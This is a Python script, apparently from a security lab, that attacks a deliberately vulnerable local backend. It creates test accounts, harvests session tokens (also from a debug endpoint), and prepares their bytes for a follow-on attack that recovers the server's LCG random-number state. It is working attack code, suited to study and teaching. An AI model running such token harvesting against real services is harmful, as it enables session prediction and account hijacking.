"""
Token Collector
Gathers session tokens from vulnerable backend for analysis

Attack Strategy:
1. Create multiple test accounts
2. Collect session tokens
3. Extract hex values for cryptanalysis
"""

import requests
import json
import time
from datetime import datetime


class TokenCollector:
    """Collects tokens from vulnerable backend"""

    def __init__(self, base_url='http://127.0.0.1:5000'):
        self.base_url = base_url
        self.collected_tokens = []

    def check_server(self):
        """Verify server is running"""
        try:
            response = requests.get(f"{self.base_url}/")
            return response.status_code == 200
        except:
            return False

    def get_server_info(self):
        """Get server information (helps with seed guessing)"""
        response = requests.get(f"{self.base_url}/server-info")
        if response.status_code == 200:
            return response.json()
        return None

    def create_user_and_collect(self, username):
        """Create a test user and collect their session token"""
        try:
            response = requests.post(
                f"{self.base_url}/create-test-user",
                json={'username': username}
            )

            if response.status_code == 200:
                data = response.json()
                token = data['token']

                # Convert hex token to integers for analysis
                token_int = int(token, 16)

                self.collected_tokens.append({
                    'username': username,
                    'token_hex': token,
                    'token_int': token_int,
                    'timestamp': time.time()
                })

                return token
            else:
                print(f"[!] Failed to create user {username}: {response.text}")
                return None

        except Exception as e:
            print(f"[!] Error: {e}")
            return None

    def collect_tokens(self, count=20):
        """Collect N tokens by creating test users"""
        print(f"[+] Collecting {count} tokens...")

        for i in range(count):
            username = f"test_user_{i}_{int(time.time())}"
            token = self.create_user_and_collect(username)

            if token:
                print(f"    [{i+1}/{count}] Collected: {token[:16]}...")
            else:
                print(f"    [{i+1}/{count}] Failed")

            # Small delay to avoid rate limiting
            time.sleep(0.1)

        print(f"\n[+] Collection complete: {len(self.collected_tokens)} tokens")

    def collect_from_existing_endpoint(self, limit=10):
        """Collect tokens from debug endpoint"""
        response = requests.get(f"{self.base_url}/tokens?limit={limit}")

        if response.status_code == 200:
            data = response.json()
            tokens = data['tokens']

            for token_data in tokens:
                token = token_data['token']
                self.collected_tokens.append({
                    'username': token_data.get('username', 'unknown'),
                    'token_hex': token,
                    'token_int': int(token, 16),
                    'timestamp': token_data['timestamp']
                })

            print(f"[+] Collected {len(tokens)} tokens from server")

    def save_tokens(self, filename='collected_tokens.json'):
        """Save collected tokens to file"""
        output = {
            'collection_time': datetime.now().isoformat(),
            'total_tokens': len(self.collected_tokens),
            'tokens': self.collected_tokens
        }

        with open(filename, 'w') as f:
            json.dump(output, f, indent=2)

        print(f"[+] Saved to {filename}")

    def extract_sequence(self):
        """
        Extract numeric sequence from tokens for state recovery
        Each token is 32 hex chars = 16 bytes = 8 LCG outputs
        """
        sequences = []

        for token_data in self.collected_tokens:
            token_hex = token_data['token_hex']

            # Split token into bytes
            bytes_list = []
            for i in range(0, len(token_hex), 2):
                byte_val = int(token_hex[i:i+2], 16)
                bytes_list.append(byte_val)

            sequences.append({
                'token': token_hex,
                'bytes': bytes_list,
                'first_4_bytes': bytes_list[:4]  # First LCG output
            })

        return sequences

    def analyze_patterns(self):
        """Basic statistical analysis of collected tokens"""
        if not self.collected_tokens:
            print("[!] No tokens collected")
            return

        print("\n" + "=" * 60)
        print("TOKEN ANALYSIS")
        print("=" * 60)

        # Frequency analysis
        all_bytes = []
        for token_data in self.collected_tokens:
            token_hex = token_data['token_hex']
            for i in range(0, len(token_hex), 2):
                byte_val = int(token_hex[i:i+2], 16)
                all_bytes.append(byte_val)

        print(f"\n[+] Total bytes collected: {len(all_bytes)}")
        print(f"[+] Unique byte values: {len(set(all_bytes))}/256")
        print(f"[+] Average byte value: {sum(all_bytes)/len(all_bytes):.2f} (expected: 127.5)")

        # Check for sequential patterns
        print("\n[+] First 5 tokens:")
        for i, token_data in enumerate(self.collected_tokens[:5]):
            print(f"    {i+1}. {token_data['token_hex']}")


def main():
    """Main execution"""
    print("=" * 60)
    print("TOKEN COLLECTION TOOL")
    print("=" * 60)

    collector = TokenCollector()

    # Check if server is running
    if not collector.check_server():
        print("\n[!] ERROR: Cannot connect to server at http://127.0.0.1:5000")
        print("[!] Please start the vulnerable backend first:")
        print("    cd vulnerable-backend")
        print("    python app.py")
        return

    print("\n[+] Server is running")

    # Get server info
    info = collector.get_server_info()
    if info:
        print(f"[+] Server started at: {info['server_start_readable']}")
        print(f"[+] Seed value: {info['server_start_time']}")
        print(f"[+] RNG type: {info['rng_type']}")

    # Collect tokens
    print("\n[+] Starting token collection...")
    collector.collect_tokens(count=20)

    # Analyze
    collector.analyze_patterns()

    # Save
    collector.save_tokens('../results/collected_tokens.json')

    # Extract sequence for state recovery
    sequences = collector.extract_sequence()

    print("\n[+] Token sequences ready for state recovery attack")
    print(f"[+] Run 'python state_recovery.py' to recover RNG state")


if __name__ == "__main__":
    main()
